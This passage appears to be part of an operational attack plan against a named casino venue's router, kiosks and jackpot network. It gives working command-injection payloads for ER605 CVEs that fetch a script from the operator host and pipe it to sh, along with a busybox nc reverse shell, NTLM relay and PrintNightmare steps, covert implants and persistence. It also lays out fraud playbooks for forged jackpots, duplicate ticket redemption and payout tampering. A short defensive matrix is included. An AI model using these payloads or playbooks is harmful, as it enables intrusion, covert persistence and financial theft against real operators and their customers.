
**Post-exploitation (root):** dump `/etc/config/network`, `firewall`, `dhcp`, `wireless` (if AP), `vpn`, `system`, plus `/tmp/`, `nvram` if present, and process list; copy `/etc/passwd` and admin hash; export to the operator host. Then:
- Add a **WireGuard server** on the router toward the operator box (or an egress `ssh -R` loop) so access survives reboots and password rotation.
- Add a DNAT/route to the gaming VLAN if one exists.
- Do **not** change time, DNS, or firewall defaults except additive rules; gaming devices are sensitive to NTP jumps.

**No-admin fallback (pre-auth), in order:**
1. **CVE-2024-5227** (root, no auth): only if PPTP server + LDAP auth are enabled. Toolkit `05b_pptp_cve_2024_5227.sh` probes TCP 1723/GRE and cycles username payloads.
2. **CVE-2024-25139** (root, no auth): cloud-brd heap overflow on ≤ 2.2.3; requires heap shaping and offset work (Section 8.2). Use only if 5227 is closed and firmware is in range.


#### 4A footnote — what root on the ER605 is worth

- Full DHCP/DNS control: new reservations, rogue DNS, WPAD, captive side effects.
- Firewall/NAT: publish internal services to the operator, DNAT across VLANs, IPSec/GRE tunnel endpoints.
- Config intelligence: PSP/PSK, PPPoE credentials, DDNS tokens, WireGuard keys, SNMP strings, VLAN IDs, port-forwards, syslog/NTP targets, Omada controller identity.
- L2 position: the router can mirror via `tcpdump`/`iptables TEE` if `CAP_NET_RAW` and kernel modules permit; otherwise use ARP spoofing from the Wi-Fi host (Phase 5).

#### 4B. WAN-side path (ISP gateway Wi-Fi in front of the ER605)

1. **Modem admin.** Identify the CPE brand from the survey. Try the printed label credentials (photograph the label from the parking area if accessible without entry) and brand defaults; many CPEs expose `admin`/`admin` or a device-specific password on the sticker **[D]**. If a captive/bootstrap wizard is active, complete it with a stable profile.
2. **Find the ER605 WAN.** DHCP leases/DMZ page on the CPE; otherwise `traceroute` from a Wi-Fi lease and read hop 1 (the ER605 WAN in `192.168.0.0/24`-adjacent ISP ranges). Record its MAC for OUI confirmation.
3. **Publish the ER605 to the operator.** Set CPE **DMZ** (or a full 1:1 forward) to the ER605 WAN IP; then reach its management/WAN services from the attacker host.
4. **Attack the exposed edge**, in order:
   - WAN admin enabled → G4A-1/G4A-2 as above;
   - **PPTP** reachable (TCP 1723/GRE) → `05b` (CVE-2024-5227);
   - **cloud-brd** reachable (discovery protocol) and fw ≤ 2.2.3 → Section 8.2;
   - UPnP (SSDP/IGD) → enumerate and open a temporary mapping;
   - known forwarded services (RMS web, TeamViewer 5938, remote console) → straight to Phase 5.
5. **DDNS race (conditional):** only if Comexe DDNS is enabled (CVE-2024-5228/5242/5243; fw 2.2.2 band). Poison/race the router's DNS responses on the WAN side to trigger the parsing bugs (Section 8.4).

**Gate G4B:** an ER605 port or admin session reachable from the WAN-side Wi-Fi. If the CPE offers “bridge/passthrough”, switching it (brief outage risk!) exposes the ER605 directly — schedule it.

#### 4C. No radio at all (V7 fallback)

- Plant a deck-of-cards-sized **wireless bridge** inside an accessible enclosure/ceiling: an OpenWrt travel router in **STA+AP (relayd) or 4G backhaul** mode. Attacker operates it only over Wi-Fi/LTE; the only physical act is the initial placement and (optionally) one Ethernet patch to a gaming drop.
- If the terminal/kiosk exposes a USB port, a **USB Wi-Fi adapter with a Windows driver** is an option, but that is a hybrid implant, not pure RF.
- Configure the bridge to **MAC-clone** a known SMIB/printer OUI, static-IP in scope, and phone-home WireGuard so it behaves like a managed venue device.

### Phase 5 — Lateral movement into RMS/CMS, POS, kiosk, and SMIB planes

**Preconditions:** a LAN-side position (native or via DNAT from the router). If only a WAN foothold exists, first create the tunnel/forward, then treat this phase as LAN.

1. **Passive harvest (10 min) before any spoof.** NetBIOS name service, LLMNR, mDNS (`_smb._tcp`, `_ipp._tcp`, `_printer._tcp`), SSDP, ARP gratuitous, SMB2 negotiate strings, RDP certificate subjects, SQL browser UDP 1434. Build a hostname→IP→role map. Expect `TERMINALUSER-PC`, `DESKTOP-*`, `KIOSK-*`, `RMS*` patterns **[D]**.
2. **SMB signing audit.** `nmap --script smb2-security-mode -p445 <targets>`. 1809 workstations normally report `Message signing enabled but not required` **[D]** — relay-candidate. DC-like hosts requiring signing are relay-relay targets only via LDAP/HTTP.
3. **NTLM relay + poisoning.** `07_smb_relay.sh`: Responder (LLMNR/NBT-NS/mDNS/WPAD answers) feeding `ntlmrelayx.py -tf targets.txt -smb2support -socks`. Any staff login or service account touching a poisoned name yields SMB sessions; from `socks`, run `smbclient`/`secretsdump.py`/`wmiexec.py`. Prefer targeting the RMS DH470 and any admin console first.
4. **Pre-auth RCE alternatives.** For 1809 hosts, `CVE-2022-26809` (RPC `rpcss`, TCP 135) is a pre-auth candidate if patched level is 2019-era **[D]**; PrintNightmare (`CVE-2021-34527`, spooler `\pipe\spoolss`) gives SYSTEM **with** valid low-priv credentials, which the relay usually supplies. Exploit only one host first and validate the shell.
5. **RMS/CMS host (DH470).** Targeted `nmap -sV` for 80/443/8080/8443/1433/1434/3389/5900/5938; MSSQL `--script ms-sql-info,ms-sql-ntlm-info`; IIS path discovery (vhosts, `/rms`, `/cms`, `/api`); TeamViewer fingerprint (`5938` open, `_teamviewer._tcp` mDNS). Attack order: MSSQL weak/blank `sa` → `xp_cmdshell`; IIS upload/traversal; TeamViewer unattended token capture; RDP with relayed creds.
6. **Kiosk/redemption plane.** If the kiosk is a Windows 1809 unit: relay to its SMB, then `wmiexec`/`smbexec`. Check for `Settings.grover`, `Standalone.dacpac`, `Linked Jackpot Configuration Utility`, UPDD directory, and the FateSystem assemblies; copy them to an analysis host. On a kiosk with an open shell, the UPDD API allows synthetic touch (Section 8.8).
7. **SMIB plane.** Identify by MAC OUI and by talker behavior on the RMS↔SMIB flows. Mirror one SMIB's socket with `bettercap` ARP spoof + `tcpdump`; determine TCP/UDP, port, and framing. If management HTTP with defaults exists, prefer read-only. Do not ARP-spoof an EGM↔SMIB path more than 10 minutes without a rollback (cash-out can hang).
8. **VLAN cleanup.** From router config, document VLAN IDs/ports; if a gaming VLAN is isolated, add one narrow DNAT/route or a second WireGuard tunnel into it. Record every state change with a revert command.

**Gate G5:** at least one authenticated admin path (SMB/RDP/WinRM/SQL) and one gaming-plane capture. Otherwise the operation remains an intelligence collection with router-root persistence.


### Phase 6 — Objective packages

Each package is independently valuable and independently reversible. The operator selects per engagement; the financial packages require the Phase 5 gates and a bench rehearsal.

#### 6.1 Jackpot-plane capture and replay (read-only first)

1. With a LAN position, `tcpdump` on the operator's Wi-Fi interface for UDP flows whose payloads begin with LiteNetLib property bytes (0x06/0x07 Connect, 0x09 unconnected, 0x01 Channeled) and whose ports are stable. A 10-minute passive window during play is enough to map peers, ports, and message cadence.
2. Parse with `06_lnl.py --listen` (prints property, connection number, PID/peer/data hexdump). Label each stream by direction (kiosk→jackpot host, jackpot host→kiosk, RMS→SMIB if bridged).
3. Replay a captured `UnconnectedMessage` (0x09) or `Channeled` payload byte-for-byte with a spoofed source to test acceptance (idempotent messages first). Because LiteNetLib has no MAC, a replay from the floor is accepted if the app doesn't dedupe by sequence/state **[D]**.
4. Forge: obtain `FateSystem.LinkedJackpot.Communications.dll` (from an SMB-read kiosk copy), decompile with ILSpy/dnSpy, map `NetSerialize` field order, and rebuild messages in C# or with `06_lnl.py` builders. Verify in vendor test mode.

#### 6.2 TITO / QR redemption duplication

- Observe the kiosk's barcode payload (any phone camera is "wireless optical") and the redemption HTTP/UDP transaction. Re-present the same ticket at a second kiosk before the first completes reconciliation, or replay the redemption request from the Wi-Fi host with the captured session.
- Validate the state machine: does the host mark a ticket `redeemed` atomically? The report's public incident intelligence says duplicate-redemption is a real failure class in this industry **[C]**.
- Measure: ticket value vs. printed payout, host-side status, and time-to-reconcile. Stop at two duplicates to bound loss.

#### 6.3 Configuration and payout tamper (kiosk-side)

- With a relayed/WinRM/SMB session on a 1809 terminal: read `settings.grover` and the Linked Jackpot Configuration Utility XML; record hashes; modify one parameter at a time (`bgjputil.exe` CLI if arguments are discoverable via `strings`), restart the game shell, observe.
- High-value targets: jackpot thresholds/contributions, payout percentage, linked-group membership, ticket denomination, RNG seed files if writable.
- Persistence via a **scheduled task** calling a staged binary from `C:\ProgramData` (writable) or a DLL search-order plant in the Games directory; keep a manifest for cleanup.

#### 6.4 Passive surveillance (intelligence product)

- Mirrored RMS↔SMIB and jackpot flows archived to the operator (hashed) for meter deltas, jackpot events, player/terminal IDs, and schedule. This package writes nothing.

#### 6.5 Availability / behavior shaping

- ESP32 `deauth <bssid>` or combo for a controlled 10–15 s outage; on Wi-Fi-only devices this is the cheapest "what happens" test (do not run mid-jackpot). Observe kiosk reconnection, SMIB retry, and alarm.
- LiteNetLib forged `Disconnect` (0x08) or duplicate `ConnectRequest` (0x06, new connection number) can knock a peer's session; useful to force re-handshake capture.

### Phase 7 — Exfiltration, cleanup, and rollback

1. **Exfil path:** WireGuard tunnel terminating on the router or ESP32 reverse TCP; fall back to the 4G drop box. Hash and encrypt archives (`age`/`gpg`), cap rate to <200 kbit/s during business hours.
2. **Rollback ledger.** Every change gets a row: target, command/UI path, timestamp, revert. Router WireGuard/DNAT/firewall rules revert first; scheduled tasks/hosted files second; ARP tables expire on their own but flush them; IPSec/PPTP config changes last (they affect staff).
3. **Leave-behinds:** optional ESP32 (covert, MAC-cloned), optional hidden WireGuard peer on the router. Remove cloned MACs that collide, restore the exact admin password placeholder if changed, and verify DHCP reservations.
4. **Evidence pack:** pcapng/portal logs/redacted configs/screenshots with SHA-256; a one-page delta summary; a "what we did not touch" list (meters, RNG, cash).
5. **Debrief triggers:** any EGM reboot, jackpot lock-up, kiosk print jam, or POS failure within 24 h is linked to the ledger and investigated before sign-off.


---

## 8. Exploit deep-dives

### 8.1 CVE-2025-7850 — WireGuard private-key command injection (authenticated root)

**Authoritative facts [C]:** Omada gateway web portal; *after admin authentication*; improper sanitization of the **WireGuard VPN private key**; arbitrary OS commands in root context; CVSS v4 `AV:A/AC:L/PR:H`, base 9.3; fixed ER605 **2.3.1 Build 20251015 Rel.78291**; sibling CVE-2025-7851 yields a root shell under restricted conditions and Forescout notes credential-less exploitation is possible in some deployments. Affected scope includes ER605, ER7206, ER706W/4G, ER7212PC, ER8411, etc.

**Why the key field:** the UI writes a UCI config and invokes a `wg`-related shell command; quoting is absent, so `;`/backtick/`$()` in the private key is evaluated by the CLI shell as root. A valid-looking base64 prefix before the separator keeps the interface usable and reduces side effects.

**Request shape (field-validate before use):** standalone Omada is LuCI-derived. Login `POST /cgi-bin/luci/` (form `username`, `password`), receive `sysAuth` cookie + `stok` token; configuration changes `POST /cgi-bin/luci/;stok=<tok>/admin/vpn/wireguard/set` (or the model-specific `.../wireguard/config`) with form fields (`iface`, `proto`, `privatekey`, `address`, `port`, ...). The exact set changes across 2.2.x/2.3.x; validate in Phase 0 with DevTools. The toolkit's `05_cve_2025_7850.py` keeps the login, payload, and callback machinery generic and tries candidate routes.

**Exploit steps:**

1. Operator: `python3 -m http.server 8000` (or the toolkit listener) hosting `p.sh`:
   ```sh
   #!/bin/sh
   (id; uname -a; cat /proc/cmdline) > /tmp/.s
   (busybox nc 10.13.37.20 4444 -e /bin/sh &) 2>/dev/null || \
   (wget -qO- "http://10.13.37.20/beacon?id=$(id -u)" >/dev/null)
   ```
2. Login and open the VPN page; capture the existing form schema.
3. Set the private key to `cgRr++/iq7MElKixscqSiK6mMW3M8S1LFO3xwn4DQzw=;wget -qO- http://10.13.37.20/p.sh|sh;` (or the backtick variant). Apply. The toolkit generates a fresh key each run; any valid 44-character base64 of 32 bytes works as the head.
4. Watch the listener; the callback arrives as root (uid 0). If no callback, try `$(...)`, a `busybox nc` reverse shell, and the blind `id>/tmp/x` oracle read via a second injection (`$(cat /tmp/x|wget -qO- http://.../?x=$(cat /tmp/x))`-style or via the UI error page).
5. Establish durability: start `dropbear` if present, or add an operator WireGuard server peer; dump config; add the tunnel-to-LAN route.

**OPSEC:** the WireGuard interface change is visible in the UI; name it like an operator convention (`wg-<site>`), use high ports, keep the allowed-IPs narrow. Save the pre-change form for exact rollback. The whole step should take < 60 s.

**Troubleshooting:** a 200 but no execution usually means the app escaped/stripped the separator — try newline, `%0a`, or a payload without spaces (`cgRr++/iq7MElKixscqSiK6mMW3M8S1LFO3xwn4DQzw=;wget${IFS}-qO-...`). A 500 means the key broke parsing; revert and use a syntactically valid base64 head.


### 8.2 CVE-2024-25139 — cloud-brd heap overflow (unauthenticated root, pre-2.2.4)

**Authoritative facts [C]:** integer overflow → heap buffer overflow in the `cloud-brd` binary, ER605 1.0.1–2.2.3, root-context code execution after heap shaping, fixed 2.2.4 Build 020240119; CVSS 3.1 10.0 `AV:N/AC:L/PR:N`. Microsoft's researchers classify it as an LPE in the repo note, but the CVE vector and the daemon's discovery role make it reachable from an adjacent network; treat reachability (UDP discovery port and whether WAN-side responds) as a gate to confirm in the lab.

**Operationalization (no public PoC as of 2026-12-07):**

1. **Fingerprint**: `nmap -sU -p 29810-29814 <er605>` plus a passive capture of the router's own discovery broadcasts; `cloud-brd` traffic is recognizable by regular small UDP datagrams and, on newer firmware, by the strings in `strings /usr/sbin/cloud-brd` once root is obtained from another path.
2. **Crash oracle**: send length-prefixed payloads with exaggerated counts/lengths (e.g., a `TLV` length of 0xFFFFFFFF or a count of 0xFFFF) using `06_lnl.py`-style raw UDP (`nmap --script` or a 40-line Python sender). Watch for reboot (`curl`/ARP continuity) or process restart.
3. **Heap shaping**: repeat the benign discovery message N times to occupy/free predictable chunks, then send the oversized one. Parameterize size, count, and inter-packet delay; the Microsoft note says shaping precedes the overflow.
4. **Control flow**: once EIP is observable (serial/`dmesg` if console, or kernel oops beacon), place the payload in the packet body. MIPS little-endian gadget work in the fixed firmware diff is the fastest route (binwalk/ghidra the two images).
5. **Persistence**: the same root bootstrap as 8.1.

**Trade-off:** 8.2 is slower and riskier (crash/reboot) than 8.1; use it only when admin credentials cannot be obtained or WAN admin is the only reachable plane and the firmware is in range.

### 8.3 CVE-2024-5227 — PPTP username injection (unauthenticated root, PPTP+LDAP only)

**Authoritative facts [C]:** username passed to `/usr/bin/pppd` without validation; network-adjacent, no auth; root; requires PPTP VPN configured with LDAP authentication; fixed 2.2.4; `AV:A/AC:H`.

**Gate:** TCP 1723 reachable **and** GRE permitted end-to-end (home routers often block proto 47; from a Wi-Fi client inside the venue, GRE is local). An Omada PPTP server greeting on 1723 and a `pppd`-style reject confirm the service; only an actual LDAP-backed setup executes the payload.

**Technique:** start a listener, then run a PPTP client with a shell-metacharacter username:

```sh
pptp 192.168.0.1 --phone "" --username 'x;wget -qO- http://10.13.37.20/p.sh|sh;' \
     --password anything --debug
```

(`05b_pptp_cve_2024_5227.sh` wraps `pptp`/`pppd`, cycles separators, and logs server replies.) The connection will usually fail authentication while the command still executes — success is the callback, not a session. Blind oracle variant: username `x;id>/tmp/y;` then read via a second request or logged error.

**OPSEC:** each attempt appears as a failed VPN login in logs; five attempts maximum, spaced 10 s. No server config change needed.

### 8.4 Comexe DDNS parsing bugs (CVE-2024-5228/5242/5243) — DNS race

**Authoritative facts [C]:** heap overflow on DNS-response handling, stack overflow on error codes, DNS-name overflow with root RCE; ER605 hw 2.6 fw 2.2.2 Build 20231017; CVSS 7.5; requires Comexe DDNS configured.

**Chain:** the router's DDNS client resolves `*.comexe.cn`-style names from its WAN resolver. An on-path attacker on the WAN segment (Wi-Fi in front of the ER605, ARP-spoofing the modem's gateway role or race-replying to the router's queries) answers first with malformed records: oversized name labels, 0xFFFF counts, and error-code paths. Because the client parses the answer in-process, the overflow is reachable without authentication; heap grooming via repeated queries precedes it (same pattern as 8.2).

**Practical note:** only worth it when 7850/5227 are closed and the build is exactly in the 2.2.2/2.2.3 band. Verify the DDNS page is enabled (**[U]**) before investing; a resolver capture showing periodic queries to the DDNS zone is the confirmation.


### 8.5 LiteNetLib / FateSystem linked-jackpot message forging

**Source-derived facts [C]:** property is the low 5 bits of byte 0 (`&0x1F`), connection number bits 5–6, fragmentation bit 7. Base header = 1 byte; `Channeled` header = 4 bytes (property, `uint16` sequence LE at 1, channel at 3); `ConnectRequest` header = 18 bytes (protocol int32 LE at 1, connection time int64 at 5, peer id int32 at 13, address length 16/28 at 17, then the SocketAddress, then app connect data — for `AcceptIfKey`, a length-prefixed UTF-8 string); `ConnectAccept` is 15 bytes; `PacketProperty`: 0 Unreliable, 1 Channeled, 2 ReliableMerged, 3 Ack, 4 Ping, 5 Pong, 6 ConnectRequest, 7 ConnectAccept, 8 Disconnect, 9 UnconnectedMessage, 10 MtuCheck, 11 MtuOk, 12 Broadcast, 13 Merged, 14+ reserved. `ProtocolId = 13`. `MaxConnectionNumber = 4`.

**Consequences for the attacker:**

- The transport is **plaintext, unauthenticated, and replay-tolerant** unless FateSystem added its own crypto (none evidenced). A Wi-Fi peer can (a) observe, (b) replay identical datagrams with a spoofed source, (c) inject fabricated app messages if the serialization schema is known.
- A **ConnectRequest can be synthesized** to impersonate a terminal: fixed 18-byte header + 16-byte IPv4 `SocketAddress` + key string. If the app uses the library's `AcceptIfKey`, only the key is checked — and keys are visible in captures of other terminals.
- **UnconnectedMessage (0x09)** is a 1-byte header plus payload, ideal for broadcast-style jackpot state/announcements.

**Where to get the schema:** any SMB-readable kiosk copy of `FateSystem.LinkedJackpot.Communications.dll` (opened with ILSpy). Search for `NetDataWriter`, `Put(`, `NetSerialize`, message-type enums; record field order, integer widths, and string prefixes. Build a Python dataclass per message type and validate against a captured real message (byte-equality of a rebuilt copy of a known-default message is the unit test).

**Replay decision tree:**

| Situation | Technique | Risk |
|---|---|---|
| Test whether the host dedupes | replay a captured heartbeat/state message unchanged | low |
| Terminal identity needed | forged ConnectRequest with captured key, then app messages | medium (peer eviction) |
| Jackpot event desired | fabricated event message from the controller's address | medium–high (financial) |
| Availability test | forged Disconnect (0x08) | low |

**Cautions:** LiteNetLib peers evict on `ConnectionNumber`/time; use an increment, not a duplicate. Hosts may require a shared sequence or nonce. Keep messages under the negotiated MTU (initial 1024 − header). Do not exceed the observed cadence.

### 8.6 NTLM relay and poisoning on a 1809 fleet

1. **Precondition:** `nmap --script smb2-security-mode -p445 <ip>` → `signing enabled but not required` = relayable; this is the default on Windows 10 workstations **[D]**. WinRM/HTTP endpoints relay only cross-protocol (LDAP/HTTP).
2. **Poison:** Responder answers LLMNR/NBT-NS/mDNS/WPAD with the operator IP, scoped to the Wi-Fi subnet. Disable Responder's SMB/HTTP servers so relayed sessions reach real targets.
3. **Relay:** `ntlmrelayx.py -tf targets.txt -smb2support -socks`; on a hit use the SOCKS sessions with `smbclient.py`/`wmiexec.py`. Target priority: DH470 (if SMB open), kiosk, POS.
4. **Upgrade:** local SAM/LSA dump from a relayed admin, hash reuse, and check for a shared local-admin password across the imaged kiosk fleet **[D]**.
5. **Caveats:** one relay per hash without `-socks`; logon-type restrictions; 445 blocked by host firewall breaks it. Do not poison the router (its MAC is static anyway).


### 8.7 PrintNightmare and RPC fallbacks on 17763.592

- **CVE-2021-34527** with any valid credential: point the session at `\pipe\spoolss` (`printnightmare.py`/`rpcdump.py`) to load a remote DLL as SYSTEM on the spooler. The kiosk prints tickets, so the spooler is running **[D]**. Use a signed DLL where possible and confirm the target's driver-install policy.
- **CVE-2022-26809** (`rpcss`, TCP 135) pre-auth: 1809-era builds without mid-2022 cumulative updates are candidates; verify with an MS-RPCE probe. Exploit maturity is high; a SYSTEM network-service shell can be unstable — one host only.
- **CVE-2021-36934** (SeriousSAM): with a local foothold, readable SAM/SYSTEM hive copies allow offline hash extraction. Post-exploitation, not entry.
- **2026 LPE wave (user-supplied intel):** the "Nightmare Eclipse" Windows LPEs (BlueHammer, YellowKey, GreenPlasma, MiniPlasma, SignDrop, …) are *local* escalations; on a 2019 build they are extra post-foothold ammunition, not radio entry. PoCs were public and later weaponized — use audited copies.

### 8.8 UPDD synthetic touch for redemption automation

`upddapi.dll` exposes `TBApiInjectTouch`, `TBApiInjectTouchEx`, and `TBApiPostPointerEvent` **[C]**. From a kiosk session (relay/WinRM) a small .NET/PowerShell host can:

1. `Add-Type` a `DllImport("upddapi.dll")` wrapper (confirm the calling convention against `upddapi.h`; `08_touch_inject.ps1` is a template with plain and Ex variants).
2. Map screen coordinates of PLAY / denomination / TAKE TICKET from the known layout and inject taps with 100–250 ms spacing.
3. Loop a full game/redemption cycle while the game process sees HID-like input.

**Caveats:** UPDD must be the active touch stack (it is, per the driver census); origin is top-left; handle multi-monitor offsets; test one tap before looping. The touch technique is local, but the session arrives over Wi-Fi, so the chain remains wireless.


---

## 9. Objective playbooks (financial and operational)

### 9.1 "Ghost jackpot" (forged progressive win)

**Preconditions:** LAN position; jackpot stream observed; schema recovered; vendor test-mode acceptance.

1. Baseline a normal jackpot message triplet (trigger → contribution → award) from a live event, byte-annotated.
2. Forge the award with a fresh terminal identity; inject from a spoofed source matching the controller/kiosk.
3. Verify at the EGM display/meter and on RMS reconciliation; capture before/after meters.
4. Roll back by letting the host recompute/attach, or record the manual adjustment entry.

**Success signal:** game accepts the award and TITO prints a matching value. **Failure modes:** dedupe by event ID, sequence mismatch, MTU split, or controller address ACL.

### 9.2 "Double dip" (TITO/QR redemption race)

1. Start a redemption at kiosk A; capture the exact barcode/QR value and request.
2. Race kiosk B with the same value, at a different terminal ID, within the reconciliation window.
3. Record both prints; then check the host's ticket status for one-ticket-two-payouts.
4. Repeat 10× to estimate reliability; abandon on a single long delay (> 60 s).

### 9.3 Payout-config drift (kiosk tamper)

- **Target:** `settings.grover` + Linked Jackpot Configuration Utility parameters on a kiosk/terminal.
- **Method:** copy → hash → change one key → restart shell → observe → restore. Prefer parameters the vendor documents as runtime-adjustable.
- **Bench first:** the same change must be reproduced on a cloned image.

### 9.4 Intelligence collection (no writes)

- Mirror jackpot/SMIB flows, enumerate hosts, dump non-secret config, hash the app tree, record screen walks. Deliver a redacted pack. This is the default if G5/G6 fail.

### 9.5 Availability demonstration

- ESP32 deauth of one BSSID for 10 s; or a forged Disconnect to one terminal; measure reconnect, SMIB retry, alarm. Do not combine with 9.1 on the same run.


---

## 10. Radio/drop-box BOM, siting, power, backhaul

### 10.1 BOM (two-tier: vehicle kit, implant kit)

| Item | Qty | Tier | Purpose/notes |
|---|---|---|---|
| MT7921AU or AWUS036ACH-class 802.11ac adapters | 2 | vehicle | One monitor/inject, one backhaul; 5 GHz for modern APs and twins |
| 12 dBi dual-band panel + 8 dBi omni + magnetic bases | 1+1 | vehicle | Sector survey, capture, twin |
| Kali laptop + 20 Ah USB-C PD pack | 1 | vehicle | Operator console |
| ESP32-S3 dev board (user firmware v3.1) | 2 | implant | One deployed, one spare; update credentials; MAC-clone a printer OUI |
| USB-C 5 Ah pack + slim enclosure + velcro | 2 | implant | 10–14 h at modest duty |
| WireGuard-capable 4G router (GL.iNet-class, EC25) + SIM | 1 | implant | Backhaul if PSK rotates; out-of-band control |
| Managed 5-port travel switch (optional) | 1 | hybrid | Only if a cabled bridge is used |
| Short Cat5e patch | 2 | hybrid | Implant patching |
| Gaff tape, zip ties, weatherproof box, tamper sticker | — | both | Mounting |
| RTL-SDR/HackRF (optional) | 1 | advanced | Sub-GHz survey only |

### 10.2 Siting

- **Vehicle:** line-of-sight to the façade/AP through glass; panel aimed at the strongest beacon sector; screen shaded.
- **Implant:** within 3 m of the AP/switch, behind signage or a ceiling-tile edge; height ≥ 1.5 m; avoid the cash office and EGM walk path.
- **Antenna:** keep the ESP32 PCB antenna facing the target, not metal.

### 10.3 Power and thermal

TX bursts draw 150–250 mA; a 5 Ah pack is ~12–20 h with idle duty. Use a fire-retardant pouch (casino heat). Reboot the unit daily to clear heap fragmentation.

### 10.4 Backhaul order

1. Reverse TCP from the ESP32 to the operator over the cracked venue PSK (repo behavior) via WireGuard addressing.
2. Router WireGuard peer added at Phase 4 (fastest, most stable).
3. 4G router (survives PSK rotation/router lockout).
4. Guest Wi-Fi re-join (last resort).

---

## 11. Detection and countermeasure matrix (blue team)

| Phase | Attacker action | Detection signal | Control |
|---|---|---|---|
| 1 | Monitor sweep | Invisible; roaming probes | — |
| 2 | PMKID/4-way | Probe/assoc churn; short deauth bursts | WPA3-SAE + PMF; long unique PSK; WPS off |
| 2 | Evil twin | Duplicate SSID/BSSID; EAP cert mismatch | Managed AP list; consistency checks |
| 3 | ARP/mDNS scan | ARP storms from one MAC | Guest isolation; DHCP snooping/DAI |
| 4A | Admin brute force | Failed logins/lockout | Unique password; WAN admin off; MFA controller |
| 4A | 7850 | New WireGuard iface; shell children | Patch ≥ 2.3.1; config-diff monitoring |
| 4B | CPE change | New open port/DMZ | Change CPE default password; DMZ review |
| 5 | LLMNR/NBT-NS poison | Answers from unexpected MAC | Disable LLMNR; SMB signing |
| 5 | Relay/RCE | SMB/RPC scans & bursts | Signing; 1809 patches; host firewall |
| 5 | Jackpot replay | Duplicate/odd UDP to jackpot ports | HMAC + sequences; gaming VLAN |
| 6 | TITO duplication | Two redemptions of one ticket | Atomic redemption; duplicate alerts |
| 6 | Deauth | Disconnect/reconnect storms | PMF; prefer 5 GHz |
| all | Rogue radio | New MAC/DHCP client | 802.1X/port security; new-MAC alerts |

**Standing recommendations:** VLANs (mgmt/POS/gaming/guest) with ACLs; WAN admin disabled; Omada MFA with named admins; firmware maintenance + rollback; external syslog; LiteNetLib HMAC/monotonic IDs; jackpot reconciliation; FIM on `settings.grover` and FateSystem/config files; kiosk shell/WDAC/PowerShell-removal lock-down.


---

## 12. Validation, dry-run, and rollback plan

### 12.1 Lab validation matrix (Phase 0)

| Test | Fixture | Pass |
|---|---|---|
| 7850 injection | ER605 2.3.0 + WireGuard page | callback as uid 0 within 30 s; rollback via saved form |
| 7850 on fixed build | ER605 2.3.1 | payload still works per vendor note (post-auth) |
| 5227 | PPTP+LDAP lab config on 2.2.2 | callback with no auth; PPTP log shows failed auth |
| 25139 | 2.2.2 + cloud-brd reachable | crash oracle reproducible; controlled reboot recovery |
| 7851 | 2.3.0 | root shell under the documented restricted condition |
| LiteNetLib forge | stock LiteNetLib server app | ConnectRequest accepted with captured key; replay accepted |
| Relay | Win10 1809 VM + SMB signing off | `socks` session; `wmiexec` as relayed user |
| PrintNightmare/RPC | 17763.592 VM | SYSTEM shell; host still boots after |
| UPDD | Win10 + UPDD trial + test app | three taps land on target coords |
| ESP32 | unit under test | reverse TCP control, scan/deauth/beacon/probe; no collateral observed |

### 12.2 Site dry-run (non-disruptive order)

1. Survey only → compare against gate list.
2. Associate with the lowest-risk SSID (guest if possible) → passive mapping, no spoof.
3. Router probe (read-only) → confirm branch and gate.
4. One exploit against the router at the quietest hour → root → revert tests (add/remove a dummy rule).
5. Passive jackpot capture 24 h → replay one heartbeat.
6. Only then financial tests, one package per day.

### 12.3 Rollback

- Pre-change export of router config (UI download) and pre-change screenshots of every page touched.
- Every write has a revert command; the ledger is reviewed before leaving the site.
- If the router destabilizes: reboot to the last saved config; if unreachable, CPE power-cycle (staff-assisted is a last resort); WireGuard peers time out harmlessly.
- Kiosk changes: restore file hashes and restart the shell; scheduled tasks deleted by name.
- ARP: `arp -d` flush on the attacker host; entries expire within minutes on targets.
- Financial: vendor-approved adjustment procedure; record event IDs for the audit trail.

### 12.4 Exit criteria

- Evidence pack complete and hashed; ledger fully reverted except approved leave-behinds; host/network health verified; debrief scheduled.

---

## 13. Risk register, open questions, and confidence

| Risk | Likelihood | Impact | Mitigation |
|---|---|---|---|
| No SSID / fully air-gapped venue | Medium | Blocks V1–V6 | V7 implant with 4G; hybrid patch only if unavoidable |
| PSK not crackable (long random) | Medium | Blocks 2A | Evil-twin portal (2C) or WAN branch (4B) |
| Router already fixed (≥ 2.3.1) | Medium | 7850 still works post-auth; pre-auth paths closed | Confirm 5227/25139/ddns gates; if all closed, stay at Phase 5 via modem and services |
| Omada admin lockout | Low | 20–60 min | 3-attempt cap, lab-verified lockout behavior, console on standby |
| 25139 crash/reboot loop | Low–Medium | EGM/floor outage | bench pre-validation, one-shot payload, UPS-backed router |
| ARP spoof breaks TITO/jackpot | Medium | Player/floor disruption | short windows, targeted pairs, revert ledger |
| Relay triggers alerts/lockout | Low | Account lockout | `-socks` first, password-spray caps, prefer service accounts |
| Kiosk app schema unknown | High | No forgery | start with replay, obtain DLL for ILSpy, vendor test mode |
| ESP32 found/removed | Low | Backhaul loss | clone OUI, hide, router + 4G fallback, serial label peeled |
| Firmware behavior differs from lab | Medium | Script misses | Phase 0 schema capture; DevTools fallback; manual procedure documented |
| Gaming-lab audit issue | Low | Compliance | no meter writes; config deltas logged and reverted; vendor test mode |

**Open questions for the operator:** exact ER605 revision/build/features; SSID inventory + whether a LAN AP exists; modem model/credentials policy; POS OS; kiosk Windows build parity; SMIB vendor/port; managed vs unmanaged switch; TeamViewer/remote-support configuration; jackpot linking topology (which units are progressive-linked); permitted outage windows.

**Confidence:** topology **[C]**; kiosk software **[C]**, fleet generalization **[U]**; router CVE applicability fully **[U]** until Phase 4 gates; LiteNetLib schema **[C]** at transport level, **[U]** at app level; financial outcomes **[D]**.


---

## 14. Sources

### Supplied workspace artifacts
- `Banilla RMS_CMS Installation_ Defensive Technical Report (1).md` — topology, components, conditional CVE list.
- `ER605 CVE and RMS_CMS Network Configuration Review.md` — CVE applicability conditions, baseline recommendations.
- `Kiosk Security Update_ Risk and CVE Analysis.md` — LTSC 1809/17763.592, update pipeline, kiosk escape, CVE-2021-34527/36934/26809 candidates.
- `POS Terminal DACPAC and Database-Configuration Security Analysis.md` — `Standalone.dacpac` handling.
- `Public Casino and Gaming-System Exploitation Threat Intelligence.md` — vendor access, TITO logic, SAS boundary model.
- `System Info & Vulnerability Scan (1) (1).docx` + 22 recon images — `TERMINALUSER-PC`, FateSystem/UPDD/MPOST/LiteNetLib inventory.
- `banilla_rms_cms_topology.png` — rendered topology.

### Vendor / primary web research (fetched 2026-12-07)
